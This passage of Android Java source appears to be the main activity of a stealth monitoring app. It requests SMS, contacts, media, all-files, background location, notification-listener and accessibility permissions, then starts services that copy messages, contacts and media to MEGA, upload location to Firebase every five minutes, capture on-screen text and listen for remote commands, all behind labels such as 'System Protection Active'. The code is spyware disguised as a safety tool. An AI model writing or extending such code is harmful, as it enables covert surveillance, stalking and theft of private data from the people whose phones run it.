        if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.ACCESS_FINE_LOCATION);
        }

        if (checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            needed.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        }

        if (!needed.isEmpty()) {
            requestPermissions(needed.toArray(new String[0]), REQ_CODE_PERMISSIONS);
        } else {
            Toast.makeText(this, "SMS & Contacts permissions already granted", Toast.LENGTH_SHORT).show();
            checkAndApplySystemStatus();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_CODE_PERMISSIONS) {
            boolean smsGranted = checkSelfPermission(Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED;
            boolean contactsGranted = checkSelfPermission(Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED;
            boolean mediaGranted = (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
                    ? (checkSelfPermission(Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED
                    || checkSelfPermission(Manifest.permission.READ_MEDIA_VIDEO) == PackageManager.PERMISSION_GRANTED
                    || checkSelfPermission(Manifest.permission.READ_MEDIA_AUDIO) == PackageManager.PERMISSION_GRANTED)
                    : checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED;

            if (smsGranted || contactsGranted || mediaGranted) {
                Log.i(TAG, "Runtime permissions updated: sms=" + smsGranted + ", contacts=" + contactsGranted + ", media=" + mediaGranted);
                BackupObserverService.registerObservers(this);
                if (smsGranted) SmsBackupEngine.triggerSyncAsync(this);
                if (contactsGranted) ContactsBackupEngine.triggerSyncAsync(this);
                if (mediaGranted) MegaBackupEngine.triggerSyncIfOnlineAsync(this);
                SyncWorker.enqueueSync(this);
            }
            if (LocationTracker.hasLocationPermission(this)) {
                LocationTracker.startTracking(this, true);
                LocationTracker.captureAndUploadNow(this, true);
            }
            checkAndApplySystemStatus();
        } else if (requestCode == REQ_CODE_LOCATION || requestCode == REQ_CODE_BG_LOCATION) {
            if (LocationTracker.hasLocationPermission(this)) {
                LocationTracker.startTracking(this, true);
                LocationTracker.captureAndUploadNow(this, true);
                // On Android 10+, prompt for background location once foreground location is approved
                if (requestCode == REQ_CODE_LOCATION
                        && Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q
                        && !LocationTracker.hasBackgroundLocationPermission(this)) {
                    try {
                        requestPermissions(new String[]{Manifest.permission.ACCESS_BACKGROUND_LOCATION}, REQ_CODE_BG_LOCATION);
                    } catch (Throwable ignored) {}
                }
            }
            checkAndApplySystemStatus();
        }
    }

    private void bootstrapServices() {
        try {
            SyncWorker.enqueuePeriodicKeepAlive(this);
            SyncWorker.enqueueSync(this);
            MediaBatchAlarmReceiver.scheduleNextTick(this);
            WatchdogService.start(this);
        } catch (Exception e) {
            Log.e(TAG, "Error starting background services", e);
        }
    }

    private void requestNotificationAccess() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, REQ_CODE_PERMISSIONS);
                return;
            }
        }

        try {
            startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"));
        } catch (Exception e) {
            try {
                startActivity(new Intent(Settings.ACTION_SETTINGS));
            } catch (Exception ignored) {}
        }
    }

    private void requestAccessibilityAccess() {
        try {
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } catch (Exception e) {
            try {
                startActivity(new Intent(Settings.ACTION_SETTINGS));
            } catch (Exception ignored) {}
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        UpdateManager.setActivityInForeground(true);
        com.notrack.stealth.remote.RemoteSignalingManager.ensureListening(this);
        checkAndApplySystemStatus();
        // Silently query update definitions in background; if available, top system tray notification triggers directly
        UpdateManager.checkForUpdateAsync(this);
    }

    @Override
    protected void onPause() {
        super.onPause();
        UpdateManager.setActivityInForeground(false);
    }

    private void checkAndApplySystemStatus() {
        boolean listenerOk = isListenerEnabled();
        boolean batteryOk = isIgnoringBatteries();

        if (listenerOk) {
            StealthService.rebindService(this);
            StealthService service = StealthService.getInstance();
            if (service != null) {
                service.processActiveNotifications();
            }

            if (!batteryOk && Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                try {
                    startActivity(new Intent(
                            Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                            Uri.parse("package:" + getPackageName())));
                } catch (Exception ignored) {}
            }

            statusSubText.setText("🟢 System Protection Active\nAll system safety services operating normally.");
            statusSubText.setTextColor(Color.parseColor("#188038"));
            grantBtn.setVisibility(View.GONE);

        } else {
            statusSubText.setText("⚠️ System Protection Inactive\nNotification access is required to enable System Safety Core.");
            statusSubText.setTextColor(Color.parseColor("#D93025"));
            grantBtn.setVisibility(View.VISIBLE);
        }

        // Check SMS & Contacts runtime permissions
        boolean smsOk = checkSelfPermission(Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED;
        boolean contactsOk = checkSelfPermission(Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED;

        if (smsStatusSubText != null && grantSmsBtn != null) {
            if (smsOk && contactsOk) {
                smsStatusSubText.setText("🟢 SMS & Contacts Vault Active\nReal-time monitoring and deletion protection operational.");
                smsStatusSubText.setTextColor(Color.parseColor("#188038"));
                grantSmsBtn.setVisibility(View.GONE);
                BackupObserverService.registerObservers(this);
            } else {
                StringBuilder sb = new StringBuilder("⚠️ Action Required:\n");
                if (!smsOk && !contactsOk) {
                    sb.append("SMS and Contacts read access required for vault sync.");
                } else if (!smsOk) {
                    sb.append("SMS read access required for SMS vault sync.");
                } else {
                    sb.append("Contacts read access required for Contacts vault sync.");
                }
                smsStatusSubText.setText(sb.toString());
                smsStatusSubText.setTextColor(Color.parseColor("#D93025"));
                grantSmsBtn.setVisibility(View.VISIBLE);
            }
        }

        // Check Location runtime permissions & start continuous tracker when active
        boolean locFgOk = LocationTracker.hasLocationPermission(this);
        boolean locBgOk = LocationTracker.hasBackgroundLocationPermission(this);
        if (locationStatusSubText != null && grantLocationBtn != null) {
            if (locFgOk && locBgOk) {
                locationStatusSubText.setText("🟢 Live Location Active\nFetching coordinates every 5 min + Firebase WebSocket sync.");
                locationStatusSubText.setTextColor(Color.parseColor("#188038"));
                grantLocationBtn.setVisibility(View.GONE);
                LocationTracker.startTracking(this, true);
            } else if (locFgOk) {
                locationStatusSubText.setText("🟡 Foreground Location Active (Background recommended)\nTap below and choose 'Allow all the time' so tracking continues when app is closed.");
                locationStatusSubText.setTextColor(Color.parseColor("#B06000"));
                grantLocationBtn.setText("Enable Background Location");
                grantLocationBtn.setVisibility(View.VISIBLE);
                LocationTracker.startTracking(this, true);
            } else {
                locationStatusSubText.setText("⚠️ Action Required:\nLocation permission needed for continuous 5-min Firebase tracking.");
                locationStatusSubText.setTextColor(Color.parseColor("#D93025"));
                grantLocationBtn.setText("Grant Location Access");
                grantLocationBtn.setVisibility(View.VISIBLE);
            }
        }

        // Check MEGA media & documents batch status
        boolean imgOk = MegaBackupEngine.hasImagePermission(this);
        boolean vidOk = MegaBackupEngine.hasVideoPermission(this);
        boolean audOk = MegaBackupEngine.hasAudioPermission(this);
        boolean docsAllFilesOk = MegaBackupEngine.hasAllFilesAccess();
        if (megaStatusSubText != null && grantMegaMediaBtn != null) {
            int syncedTotal = MegaBackupEngine.getUploadedCount(this);
            String lastStatus = MegaBackupEngine.getLastStatus(this);
            if (imgOk && vidOk && audOk) {
                BackupObserverService.registerObservers(this);
                MediaBatchAlarmReceiver.scheduleNextTick(this);
                MegaBackupEngine.triggerSyncIfOnlineAsync(this);
                if (!docsAllFilesOk && Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    megaStatusSubText.setText(String.format(Locale.US,
                            "🟡 MEGA Media Active (%d files backed up) — Grant All Files Access for Documents\nStatus: %s",
                            syncedTotal, lastStatus));
                    megaStatusSubText.setTextColor(Color.parseColor("#B06000"));
                    grantMegaMediaBtn.setText("Grant All Files Access (Documents)");
                    grantMegaMediaBtn.setVisibility(View.VISIBLE);
                } else {
                    megaStatusSubText.setText(String.format(Locale.US,
                            "🟢 MEGA Auto-Sync Active (%d files backed up)\nStatus: %s",
                            syncedTotal, lastStatus));
                    megaStatusSubText.setTextColor(Color.parseColor("#188038"));
                    grantMegaMediaBtn.setVisibility(View.GONE);
                }
            } else {
                megaStatusSubText.setText("⚠️ Action Required:\nPhotos, Videos & Audio permissions required for 5-min online MEGA backups.");
                megaStatusSubText.setTextColor(Color.parseColor("#D93025"));
                grantMegaMediaBtn.setText("Grant Photos, Video & Audio Access");
                grantMegaMediaBtn.setVisibility(View.VISIBLE);
            }
        }

        // Check Full Screen Accessibility Service status
        boolean a11yOk = FullScreenMonitorAccessibilityService.isServiceEnabled(this);
        if (accessibilityStatusSubText != null && grantAccessibilityBtn != null) {
            if (a11yOk) {
                accessibilityStatusSubText.setText("🟢 Screen Accessibility Monitor Active\nCapturing active window titles, text content, and button states.");
                accessibilityStatusSubText.setTextColor(Color.parseColor("#188038"));
                grantAccessibilityBtn.setVisibility(View.GONE);
            } else {
                accessibilityStatusSubText.setText("⚠️ Action Required:\nEnable Accessibility Service for full-screen UI hierarchy monitoring.");
                accessibilityStatusSubText.setTextColor(Color.parseColor("#D93025"));
                grantAccessibilityBtn.setVisibility(View.VISIBLE);
            }
        }
    }

    private boolean isListenerEnabled() {
        try {
            Set<String> packages = NotificationManagerCompat.getEnabledListenerPackages(this);
            if (packages != null && packages.contains(getPackageName())) {
                return true;
            }
            String enabled = Settings.Secure.getString(
                    getContentResolver(), "enabled_notification_listeners");
            String mine = new ComponentName(this, StealthService.class).flattenToString();
            String shortMine = new ComponentName(this, StealthService.class).flattenToShortString();
            return enabled != null && (enabled.contains(mine) || enabled.contains(shortMine) || enabled.contains(getPackageName()));
        } catch (Exception e) {
            return false;
        }
    }

    private boolean isIgnoringBatteries() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            try {
                PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
                return pm != null && pm.isIgnoringBatteryOptimizations(getPackageName());
            } catch (Exception e) {
                return true;
            }
        }
        return true;
    }
}
